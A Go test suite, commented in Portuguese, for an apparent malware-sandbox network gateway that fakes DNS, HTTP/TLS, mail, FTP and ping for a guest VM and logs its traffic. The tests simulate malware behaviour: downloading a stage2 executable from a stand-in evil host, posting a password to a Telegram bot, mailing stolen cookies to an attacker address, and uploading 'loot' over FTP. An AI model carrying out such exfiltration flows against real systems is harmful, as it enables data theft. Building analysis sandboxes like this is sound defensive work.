package main

import (
	"bufio"
	"bytes"
	"compress/gzip"
	"context"
	"crypto/sha256"
	"crypto/tls"
	"crypto/x509"
	"debug/pe"
	"encoding/base64"
	"encoding/binary"
	"encoding/hex"
	"encoding/json"
	"fmt"
	"io"
	"net"
	"net/http"
	"net/http/httptest"
	"net/netip"
	"net/textproto"
	"os"
	"path/filepath"
	"strings"
	"sync"
	"testing"
	"time"

	"github.com/miekg/dns"
	"gvisor.dev/gvisor/pkg/buffer"
	"gvisor.dev/gvisor/pkg/tcpip"
	"gvisor.dev/gvisor/pkg/tcpip/adapters/gonet"
	"gvisor.dev/gvisor/pkg/tcpip/checksum"
	"gvisor.dev/gvisor/pkg/tcpip/header"
	"gvisor.dev/gvisor/pkg/tcpip/link/channel"
	"gvisor.dev/gvisor/pkg/tcpip/link/ethernet"
	"gvisor.dev/gvisor/pkg/tcpip/network/arp"
	"gvisor.dev/gvisor/pkg/tcpip/network/ipv4"
	"gvisor.dev/gvisor/pkg/tcpip/stack"
	"gvisor.dev/gvisor/pkg/tcpip/transport/tcp"
	"gvisor.dev/gvisor/pkg/tcpip/transport/udp"
)

const guestMAC = "\x52\x54\x00\x12\x34\x56"

var guestIP = netip.MustParseAddr("192.168.1.104")

// vm e a VM do teste: outra pilha TCP/IP, ligada ao gateway pelos quadros Ethernet, como o QEMU.
type vm struct {
	t     *testing.T
	stack *stack.Stack
	wire  net.Conn
	mu    sync.Mutex
	dir   string
	gw    *Gateway
	// Quadros que chegaram do gateway, para os testes de DHCP e ARP.
	frames chan []byte
}

func boot(t *testing.T, cfg Config) *vm {
	t.Helper()
	cfg.Dir, cfg.Guest = t.TempDir(), guestIP
	if err := os.MkdirAll(filepath.Join(cfg.Dir, "files"), 0o700); err != nil {
		t.Fatal(err)
	}
	gw, err := NewGateway(cfg)
	if err != nil {
		t.Fatal(err)
	}
	host, guest := net.Pipe()
	go gw.Serve(host)
	v := &vm{t: t, wire: guest, dir: cfg.Dir, gw: gw, frames: make(chan []byte, 64)}
	link := channel.New(1024, mtu+14, tcpip.LinkAddress(guestMAC))
	v.stack = stack.New(stack.Options{
		NetworkProtocols:   []stack.NetworkProtocolFactory{ipv4.NewProtocol, arp.NewProtocol},
		TransportProtocols: []stack.TransportProtocolFactory{tcp.NewProtocol, udp.NewProtocol},
	})
	if e := v.stack.CreateNIC(1, ethernet.New(link)); e != nil {
		t.Fatal(e)
	}
	addr := tcpip.ProtocolAddress{Protocol: ipv4.ProtocolNumber, AddressWithPrefix: netip.PrefixFrom(guestIP, 24)}
	if e := v.stack.AddProtocolAddress(1, addr, stack.AddressProperties{}); e != nil {
		t.Fatal(e)
	}
	v.stack.SetRouteTable([]tcpip.Route{
		{Destination: addr.AddressWithPrefix.Masked(), NIC: 1},
		{Destination: header.IPv4EmptySubnet, Gateway: routerIP, NIC: 1},
	})
	ctx, cancel := context.WithCancel(context.Background())
	t.Cleanup(func() { cancel(); guest.Close(); v.stack.Close() })
	go func() {
		for {
			pkt := link.ReadContext(ctx)
			if pkt == nil {
				return
			}
			v.transmit(pkt.ToView().AsSlice())
			pkt.DecRef()
		}
	}()
	go func() {
		head := make([]byte, 4)
		for {
			if _, err := io.ReadFull(guest, head); err != nil {
				return
			}
			frame := make([]byte, binary.BigEndian.Uint32(head))
			if _, err := io.ReadFull(guest, frame); err != nil {
				return
			}
			select {
			case v.frames <- frame:
			default:
			}
			pkt := stack.NewPacketBuffer(stack.PacketBufferOptions{Payload: buffer.MakeWithData(frame)})
			link.InjectInbound(0, pkt)
			pkt.DecRef()
		}
	}()
	return v
}

func (v *vm) transmit(frame []byte) {
	v.mu.Lock()
	defer v.mu.Unlock()
	_, _ = v.wire.Write(append(binary.BigEndian.AppendUint32(nil, uint32(len(frame))), frame...))
}

func (v *vm) dial(addr string) (net.Conn, error) {
	ap := netip.MustParseAddrPort(addr)
	ctx, cancel := context.WithTimeout(context.Background(), 5*time.Second)
	defer cancel()
	return gonet.DialContextTCP(ctx, v.stack, tcpip.FullAddress{NIC: 1, Addr: ap.Addr(), Port: ap.Port()}, ipv4.ProtocolNumber)
}

func (v *vm) must(addr string) net.Conn {
	v.t.Helper()
	c, err := v.dial(addr)
	if err != nil {
		v.t.Fatalf("%s: %v", addr, err)
	}
	v.t.Cleanup(func() { c.Close() })
	return c
}

func (v *vm) query(name string, qtype uint16) *dns.Msg {
	v.t.Helper()
	c, err := gonet.DialUDP(v.stack, nil, &tcpip.FullAddress{NIC: 1, Addr: routerIP, Port: 53}, ipv4.ProtocolNumber)
	if err != nil {
		v.t.Fatal(err)
	}
	defer c.Close()
	_ = c.SetDeadline(time.Now().Add(5 * time.Second))
	q := new(dns.Msg)
	q.SetQuestion(dns.Fqdn(name), qtype)
	raw, _ := q.Pack()
	_, _ = c.Write(raw)
	buf := make([]byte, 4096)
	n, err := c.Read(buf)
	if err != nil {
		v.t.Fatalf("dns %s: %v", name, err)
	}
	out := new(dns.Msg)
	if err := out.Unpack(buf[:n]); err != nil {
		v.t.Fatal(err)
	}
	return out
}

func (v *vm) resolve(name string) string {
	v.t.Helper()
	for _, rr := range v.query(name, dns.TypeA).Answer {
		if a, ok := rr.(*dns.A); ok {
			return a.A.String()
		}
	}
	v.t.Fatalf("%s sem endereço", name)
	return ""
}

// client e um HTTP que resolve e conecta por dentro da VM.
func (v *vm) client(roots *x509.CertPool) *http.Client {
	dial := func(_ context.Context, _, addr string) (net.Conn, error) {
		host, port, _ := net.SplitHostPort(addr)
		if net.ParseIP(host) == nil {
			host = v.resolve(host)
		}
		return v.dial(net.JoinHostPort(host, port))
	}
	return &http.Client{Timeout: 10 * time.Second, Transport: &http.Transport{
		DialContext: dial, TLSClientConfig: &tls.Config{RootCAs: roots}, ForceAttemptHTTP2: true,
	}}
}

func (v *vm) roots() *x509.CertPool {
	raw, err := os.ReadFile(filepath.Join(v.dir, "ca.pem"))
	if err != nil {
		v.t.Fatal(err)
	}
	pool := x509.NewCertPool()
	pool.AppendCertsFromPEM(raw)
	return pool
}

// event espera o evento que o teste procura.
func (v *vm) event(what string, match func(Event) bool) Event {
	v.t.Helper()
	deadline := time.Now().Add(6 * time.Second)
	for {
		raw, _ := os.ReadFile(filepath.Join(v.dir, "events.jsonl"))
		for line := range bytes.Lines(raw) {
			var e Event
			if json.Unmarshal(line, &e) == nil && match(e) {
				return e
			}
		}
		if time.Now().After(deadline) {
			v.t.Fatalf("sem o evento: %s\n%s", what, raw)
		}
		time.Sleep(20 * time.Millisecond)
	}
}

func get(t *testing.T, c *http.Client, url string) (*http.Response, string) {
	t.Helper()
	resp, err := c.Get(url)
	if err != nil {
		t.Fatalf("%s: %v", url, err)
	}
	defer resp.Body.Close()
	body, err := io.ReadAll(resp.Body)
	if err != nil {
		t.Fatal(err)
	}
	return resp, string(body)
}

func sum(b []byte) string { s := sha256.Sum256(b); return hex.EncodeToString(s[:]) }

func TestDHCPandARP(t *testing.T) {
	v := boot(t, Config{Mode: "fake"})
	request := func(kind byte, options ...byte) []byte {
		p := make([]byte, 240)
		p[0], p[1], p[2] = 1, 1, 6
		copy(p[28:], guestMAC)
		binary.BigEndian.PutUint32(p[236:], 0x63825363)
		p = append(append(append(p, 53, 1, kind), options...), 255)
		pkt := make([]byte, 28+len(p))
		ip := header.IPv4(pkt)
		ip.Encode(&header.IPv4Fields{TotalLength: uint16(len(pkt)), TTL: 64, Protocol: 17, DstAddr: netip.AddrFrom4([4]byte{255, 255, 255, 255})})
		header.UDP(pkt[20:]).Encode(&header.UDPFields{SrcPort: 68, DstPort: 67, Length: uint16(8 + len(p))})
		copy(pkt[28:], p)
		v.transmit(append(append(append([]byte{}, broadcast...), guestMAC+"\x08\x00"...), pkt...))
		select {
		case f := <-v.frames:
			ip := header.IPv4(f[14:])
			if !ip.IsChecksumValid() {
				t.Error("checksum do IP errado")
			}
			return f[14+28:]
		case <-time.After(3 * time.Second):
			t.Fatal("sem resposta do DHCP")
			return nil
		}
	}
	offer := request(1)
	if ip, _ := netip.AddrFromSlice(offer[16:20]); ip != guestIP || offer[242] != 2 {
		t.Fatalf("oferta %v tipo %d", ip, offer[242])
	}
	if !bytes.Contains(offer[240:], []byte{3, 4, 192, 168, 1, 1, 6, 4, 192, 168, 1, 1}) {
		t.Error("oferta sem roteador e DNS")
	}
	if ack := request(3, 50, 4, 192, 168, 1, 104); ack[242] != 5 {
		t.Errorf("esperava ACK, veio %d", ack[242])
	}
	if nak := request(3, 50, 4, 10, 0, 2, 15); nak[242] != 6 {
		t.Errorf("endereço de outra rede: esperava NAK, veio %d", nak[242])
	}

	arpFor := func(ip netip.Addr) bool {
		p := make([]byte, 28)
		copy(p, []byte{0, 1, 8, 0, 6, 4, 0, 1})
		copy(p[8:], guestMAC)
		copy(p[24:], ip.AsSlice())
		v.transmit(append(append(append([]byte{}, broadcast...), guestMAC+"\x08\x06"...), p...))
		select {
		case f := <-v.frames:
			return binary.BigEndian.Uint16(f[12:]) == etherARP && f[21] == 2
		case <-time.After(300 * time.Millisecond):
			return false
		}
	}
	if !arpFor(routerIP) {
		t.Error("o roteador não respondeu ao ARP")
	}
	// A conferencia de endereco duplicado: ninguem mais tem o IP da VM.
	if arpFor(guestIP) || arpFor(netip.MustParseAddr("192.168.1.50")) {
		t.Error("ARP respondido por endereço que não existe")
	}
}

func TestFakeDNS(t *testing.T) {
	v := boot(t, Config{Mode: "fake"})
	a := v.resolve("c2.example.com")
	if !netip.MustParsePrefix("198.18.0.0/15").Contains(netip.MustParseAddr(a)) {
		t.Errorf("endereço fora da faixa de teste: %s", a)
	}
	if b := v.resolve("C2.example.com"); b != a {
		t.Errorf("o mesmo nome mudou de endereço: %s e %s", a, b)
	}
	if v.resolve("outro.example.com") == a {
		t.Error("dois nomes no mesmo endereço")
	}
	for _, name := range []string{"wpad", "wpad.casa.lan", "servidor.local", "1.1.168.192.in-addr.arpa"} {
		if r := v.query(name, dns.TypeA); r.Rcode != dns.RcodeNameError {
			t.Errorf("%s deveria não existir", name)
		}
	}
	if r := v.query("c2.example.com", dns.TypeAAAA); r.Rcode != dns.RcodeSuccess || len(r.Answer) != 0 {
		t.Error("AAAA deveria vir vazio")
	}
	if v.resolve(ncsiHost) != ncsiAddr {
		t.Error("o Windows não vai achar que tem internet")
	}
	e := v.event("dns", func(e Event) bool { return e.Kind == "dns" && e.Host == "c2.example.com" && e.QType == "A" })
	if !e.Simulated || e.Proto != "udp" || len(e.Answers) != 1 || e.Answers[0] != a {
		t.Errorf("%+v", e)
	}
}

func TestFakeHTTP(t *testing.T) {
	v := boot(t, Config{Mode: "fake"})
	c := v.client(v.roots())
	if _, body := get(t, c, "http://www.msftconnecttest.com/connecttest.txt"); body != "Microsoft Connect Test" {
		t.Errorf("conferência do Windows: %q", body)
	}
	if _, body := get(t, c, "http://api.ipify.org/"); body != publicIP {
		t.Errorf("IP: %q", body)
	}
	_, exe := get(t, c, "https://evil.example.net/stage2.exe?x=1")
	if f, err := pe.NewFile(strings.NewReader(exe)); err != nil || f.Machine != pe.IMAGE_FILE_MACHINE_I386 {
		t.Errorf("o .exe simulado não é um PE: %v", err)
	}
	resp, err := c.Post("https://api.telegram.org/bot123:ABC/sendMessage", "application/json", strings.NewReader(`{"text":"senha=1"}`))
	if err != nil {
		t.Fatal(err)
	}
	resp.Body.Close()
	e := v.event("telegram", func(e Event) bool { return e.Kind == "http" && e.Host == "api.telegram.org" })
	if e.URL != "https://api.telegram.org/bot123:ABC/sendMessage" || !e.TLS || !e.Simulated || e.Status != 200 ||
		string(e.Request.Preview) != `{"text":"senha=1"}` || e.Request.SHA256 != sum([]byte(`{"text":"senha=1"}`)) {
		t.Errorf("%+v", e)
	}
	keys, _ := os.ReadFile(filepath.Join(v.dir, "keys.log"))
	if !bytes.Contains(keys, []byte("CLIENT_")) {
		t.Error("sem as chaves do TLS para o Wireshark")
	}

	// Malware antigo: TLS 1.0, troca de chave RSA e sem conferir o certificado, por IP.
	old := tls.Client(v.must("45.1.2.3:8443"), &tls.Config{
		InsecureSkipVerify: true, MinVersion: tls.VersionTLS10, MaxVersion: tls.VersionTLS10,
		CipherSuites: []uint16{tls.TLS_RSA_WITH_AES_128_CBC_SHA},
	})
	if err := old.Handshake(); err != nil {
		t.Errorf("TLS 1.0: %v", err)
	}
	fmt.Fprint(old, "GET /gate.php HTTP/1.0\r\n\r\n")
	if raw, _ := io.ReadAll(old); !bytes.HasPrefix(raw, []byte("HTTP/1.1 200")) {
		t.Errorf("%q", raw)
	}
	v.event("url com a porta", func(e Event) bool { return e.URL == "https://45.1.2.3:8443/gate.php" })

	// Quem confere o certificado recusa a CA; a tentativa fica registrada.
	if _, err := v.client(x509.NewCertPool()).Get("https://pinado.example.org/"); err == nil {
		t.Error("deveria recusar a CA")
	}
	if e := v.event("recusa", func(e Event) bool { return e.Kind == "tls" && e.Host == "pinado.example.org" }); e.Error == "" {
		t.Error("sem o motivo")
	}
}

func TestFakeMail(t *testing.T) {
	v := boot(t, Config{Mode: "fake"})
	conn := v.must(v.resolve("mail.vitima.com") + ":587")
	c := textproto.NewConn(conn)
	expect := func(code int, format string, args ...any) string {
		t.Helper()
		if format != "" {
			_ = c.PrintfLine(format, args...)
		}
		_, msg, err := c.ReadResponse(code)
		if err != nil {
			t.Fatalf("%s: %v", format, err)
		}
		return msg
	}
	expect(220, "")
	if !strings.Contains(expect(250, "EHLO pc"), "STARTTLS") {
		t.Error("sem STARTTLS")
	}
	expect(220, "STARTTLS")
	secure := tls.Client(conn, &tls.Config{RootCAs: v.roots(), ServerName: "mail.vitima.com"})
	if err := secure.Handshake(); err != nil {
		t.Fatal(err)
	}
	c = textproto.NewConn(secure)
	expect(250, "EHLO pc")
	expect(334, "AUTH LOGIN")
	expect(334, "%s", base64.StdEncoding.EncodeToString([]byte("logs@vitima.com")))
	expect(235, "%s", base64.StdEncoding.EncodeToString([]byte("s3nh@")))
	expect(250, "MAIL FROM:<logs@vitima.com>")
	expect(250, "RCPT TO:<ladrao@evil.example>")
	expect(354, "DATA")
	expect(250, "Subject: PW_PC\r\n\r\ncookies\r\n.")
	expect(221, "QUIT")
	e := v.event("mail", func(e Event) bool { return e.Kind == "mail" })
	if e.User != "logs@vitima.com" || e.Password != "s3nh@" || e.From != "logs@vitima.com" || len(e.To) != 1 ||
		e.To[0] != "ladrao@evil.example" || !e.TLS || !strings.Contains(string(e.Request.Preview), "PW_PC") {
		t.Errorf("%+v", e)
	}
}

func TestFakeFTPandRaw(t *testing.T) {
	v := boot(t, Config{Mode: "fake"})
	ip := v.resolve("ftp.evil.example")
	c := textproto.NewConn(v.must(ip + ":21"))
	expect := func(code int, line string) string {
		t.Helper()
		if line != "" {
			_ = c.PrintfLine("%s", line)
		}
		_, msg, err := c.ReadResponse(code)
		if err != nil {
			t.Fatalf("%s: %v", line, err)
		}
		return msg
	}
	expect(220, "")
	expect(331, "USER bot")
	expect(230, "PASS segredo")
	var h [4]int
	var p1, p2 int
	msg := expect(227, "PASV")
	if _, err := fmt.Sscanf(msg[strings.Index(msg, "("):], "(%d,%d,%d,%d,%d,%d)", &h[0], &h[1], &h[2], &h[3], &p1, &p2); err != nil {
		t.Fatal(err)
	}
	_ = c.PrintfLine("STOR /up/PC-01.zip")
	data := v.must(fmt.Sprintf("%d.%d.%d.%d:%d", h[0], h[1], h[2], h[3], p1<<8|p2))
	loot := bytes.Repeat([]byte("dados"), 20_000)
	go func() { _, _ = data.Write(loot); data.Close() }()
	expect(150, "")
	expect(226, "")
	e := v.event("ftp", func(e Event) bool { return e.Kind == "ftp" && e.Method == "STOR" })
	if e.User != "bot" || e.Password != "segredo" || e.Path != "/up/PC-01.zip" || e.Request.Size != int64(len(loot)) || e.Request.SHA256 != sum(loot) {
		t.Errorf("%+v", e)
	}

	raw := v.must("45.9.9.9:4444")
	_, _ = raw.Write([]byte("\x00\x01HELLO"))
	raw.Close()
	e = v.event("raw", func(e Event) bool { return e.Kind == "raw" && e.DstPort == 4444 })
	if string(e.Request.Preview) != "\x00\x01HELLO" || e.Dst != "45.9.9.9" {
		t.Errorf("%+v", e)
	}
	if _, err := v.dial("10.0.0.5:445"); err == nil {
		t.Error("a rede interna não deveria responder")
	}
	v.event("rede interna", func(e Event) bool { return e.Kind == "blocked" && e.Dst == "10.0.0.5" })
}

func TestPing(t *testing.T) {
	v := boot(t, Config{Mode: "fake"})
	ping := func(dst string) bool {
		p := make([]byte, 28+32)
		ip := header.IPv4(p)
		ip.Encode(&header.IPv4Fields{
			TotalLength: uint16(len(p)), TTL: 128, Protocol: 1, SrcAddr: guestIP, DstAddr: netip.MustParseAddr(dst),
		})
		ip.SetChecksum(^ip.CalculateChecksum())
		echo := header.ICMPv4(p[20:])
		echo.SetType(header.ICMPv4Echo)
		copy(p[28:], "abcdefghijklmnopqrstuvwabcdefghi")
		echo.SetChecksum(^checksum.Checksum(echo, 0))
		v.transmit(append(append(append([]byte{}, routerMAC...), guestMAC+"\x08\x00"...), p...))
		select {
		case f := <-v.frames:
			ip, echo := header.IPv4(f[14:74]), header.ICMPv4(f[34:74])
			return ip.IsChecksumValid() && ip.SourceAddress().String() == dst && echo.Type() == header.ICMPv4EchoReply &&
				checksum.Checksum(echo, 0) == 0xffff && string(echo[8:12]) == "abcd"
		case <-time.After(300 * time.Millisecond):
			return false
		}
	}
	if !ping("8.8.8.8") || !ping("192.168.1.1") || ping("10.1.2.3") {
		t.Error("ping")
	}
	v.event("ping", func(e Event) bool { return e.Kind == "ping" && e.Dst == "8.8.8.8" })
}

func TestNTP(t *testing.T) {
	at := time.Date(2026, 12, 24, 1, 2, 3, 500_000_000, time.UTC)
	out := ntp(append([]byte{0x23}, make([]byte, 47)...), at)
	got := time.Unix(int64(binary.BigEndian.Uint32(out[40:]))-2208988800, int64(binary.BigEndian.Uint32(out[44:]))*1e9>>32)
	if d := got.Sub(at); d.Abs() > time.Millisecond || out[0] != 0x24 {
		t.Errorf("hora %v, cabeçalho %x", got, out[0])
	}
}

// internet monta o proxy de saida do teste: leva cada destino a um servidor local.
func internet(t *testing.T, routes map[string]string) string {
	proxy := httptest.NewServer(http.HandlerFunc(func(w http.ResponseWriter, r *http.Request) {
		target, ok := routes[r.Host]
		if r.Method != http.MethodConnect || !ok {
			w.Header().Set(blockedHeader, "destino%20recusado")
			w.WriteHeader(http.StatusForbidden)
			return
		}
		out, err := net.Dial("tcp", target)
		if err != nil {
			w.WriteHeader(http.StatusBadGateway)
			return
		}
		in, _, _ := w.(http.Hijacker).Hijack()
		fmt.Fprint(in, "HTTP/1.1 200 Connection Established\r\n\r\n")
		go func() { _, _ = io.Copy(out, in); _ = out.(*net.TCPConn).CloseWrite() }()
		_, _ = io.Copy(in, out)
		in.Close()
	}))
	t.Cleanup(proxy.Close)
	return strings.TrimPrefix(proxy.URL, "http://")
}

func TestInternet(t *testing.T) {
	payload := append([]byte("MZ"), bytes.Repeat([]byte("codigo"), 50_000)...)
	mux := http.NewServeMux()
	mux.HandleFunc("/drop.bin", func(w http.ResponseWriter, _ *http.Request) {
		w.Header().Set("Content-Encoding", "gzip")
		z := gzip.NewWriter(w)
		_, _ = z.Write(payload)
		z.Close()
	})
	mux.HandleFunc("/gate", func(w http.ResponseWriter, r *http.Request) {
		_, _ = io.Copy(io.Discard, r.Body)
		fmt.Fprint(w, "comando=dormir")
	})
	plain := httptest.NewServer(mux)
	defer plain.Close()
	secure := httptest.NewUnstartedServer(mux)
	secure.TLS = &tls.Config{NextProtos: []string{"h2", "http/1.1"}}
	secure.StartTLS()
	defer secure.Close()

	// Servidor que fala primeiro (como SSH ou um C2 proprio).
	banner, _ := net.Listen("tcp", "127.0.0.1:0")
	defer banner.Close()
	go func() {
		for {
			c, err := banner.Accept()
			if err != nil {
				return
			}
			fmt.Fprint(c, "OLA\n")
			line, _ := bufio.NewReader(c).ReadString('\n')
			fmt.Fprintf(c, "eco %s", line)
			c.Close()
		}
	}()

	server := &dns.Server{Net: "tcp", Addr: "127.0.0.1:0", Handler: dns.HandlerFunc(func(w dns.ResponseWriter, q *dns.Msg) {
		r := new(dns.Msg)
		r.SetReply(q)
		if q.Question[0].Name == "example.com." {
			rr, _ := dns.NewRR("example.com. 60 IN A 93.184.216.34")
			r.Answer = []dns.RR{rr}
		} else {
			r.Rcode = dns.RcodeNameError
		}
		_ = w.WriteMsg(r)
	})}
	ln, _ := net.Listen("tcp", "127.0.0.1:0")
	server.Listener = ln
	go server.ActivateAndServe()
	defer server.Shutdown()

	routes := map[string]string{
		"9.9.9.9:53":          ln.Addr().String(),
		"93.184.216.34:80":    strings.TrimPrefix(plain.URL, "http://"),
		"93.184.216.34:443":   strings.TrimPrefix(secure.URL, "https://"),
		"93.184.216.34:7777":  banner.Addr().String(),
		"93.184.216.34:12345": "127.0.0.1:1",
	}
	v := boot(t, Config{Mode: "internet", Inspect: true, Proxy: internet(t, routes), Resolver: "9.9.9.9:53"})

	if r := v.query("naoexiste.example", dns.TypeA); r.Rcode != dns.RcodeNameError {
		t.Errorf("rcode %d", r.Rcode)
	}
	c := v.client(v.roots())
	resp, body := get(t, c, "https://example.com/drop.bin")
	if body != string(payload) || resp.ProtoMajor != 1 {
		t.Errorf("%d bytes por HTTP/%d", len(body), resp.ProtoMajor)
	}
	e := v.event("download", func(e Event) bool { return e.Kind == "http" && strings.HasSuffix(e.URL, "/drop.bin") })
	if e.URL != "https://example.com/drop.bin" || e.Simulated || e.Response.SHA256 != sum(payload) || !e.Response.Saved || len(e.Response.Preview) != previewBytes {
		t.Errorf("%s %+v", e.URL, e.Response)
	}
	if saved, _ := os.ReadFile(filepath.Join(v.dir, "files", e.Response.SHA256)); !bytes.Equal(saved, payload) {
		t.Errorf("arquivo guardado com %d bytes", len(saved))
	}
	tlsEvent := v.event("tls", func(e Event) bool { return e.Kind == "tls" })
	if tlsEvent.Cert == nil || tlsEvent.Cert.Problem != "autoassinado" || tlsEvent.ALPN != "http/1.1" {
		t.Errorf("%+v", tlsEvent)
	}

	// POST e GET na mesma conexao, sem TLS.
	r2, err := c.Post("http://example.com/gate", "text/plain", strings.NewReader("id=PC-01"))
	if err != nil {
		t.Fatal(err)
	}
	r2.Body.Close()
	e = v.event("gate", func(e Event) bool { return e.Kind == "http" && e.Method == "POST" })
	if string(e.Request.Preview) != "id=PC-01" || string(e.Response.Preview) != "comando=dormir" {
		t.Errorf("%+v", e)
	}

	talk := v.must("93.184.216.34:7777")
	r := bufio.NewReader(talk)
	if line, _ := r.ReadString('\n'); line != "OLA\n" {
		t.Errorf("%q", line)
	}
	fmt.Fprint(talk, "ping\n")
	if line, _ := r.ReadString('\n'); line != "eco ping\n" {
		t.Errorf("%q", line)
	}
	talk.Close()
	e = v.event("raw", func(e Event) bool { return e.Kind == "raw" && e.DstPort == 7777 })
	if string(e.Request.Preview) != "ping\n" || !strings.HasPrefix(string(e.Response.Preview), "OLA") || e.Host != "example.com" {
		t.Errorf("%+v", e)
	}

	// Certificado conferido: a primeira conexao falha, a segunda passa fechada ate o servidor.
	pinned := x509.NewCertPool()
	pinned.AddCert(secure.Certificate())
	strict := v.client(pinned)
	if _, err := strict.Get("https://example.com/gate"); err == nil {
		t.Error("deveria recusar a CA na primeira vez")
	}
	strict.CloseIdleConnections()
	if _, body := get(t, strict, "https://example.com/gate"); body != "comando=dormir" {
		t.Errorf("%q", body)
	}

	for addr, why := range map[string]string{
		"93.184.216.34:445": "porta de propagação", "192.168.0.10:80": "rede interna",
		"8.8.4.4:80": "destino recusado", "93.184.216.34:12345": "o destino não respondeu",
	} {
		if _, err := v.dial(addr); err == nil {
			t.Errorf("%s deveria ser recusado", addr)
		}
		v.event(addr, func(e Event) bool {
			return e.Kind == "blocked" && net.JoinHostPort(e.Dst, fmt.Sprint(e.DstPort)) == addr && e.Error == why
		})
	}
	// E-mail nunca sai: quem responde e o simulador.
	if _, err := textproto.NewConn(v.must("93.184.216.34:25")).ReadLine(); err != nil {
		t.Error(err)
	}
}

func TestFakeNeverDials(t *testing.T) {
	g := &Gateway{cfg: Config{Mode: "fake", Proxy: "127.0.0.1:1"}}
	if _, err := g.dial("1.1.1.1:53"); err == nil || err.Error() != "sem saída neste modo" {
		t.Error(err)
	}
}
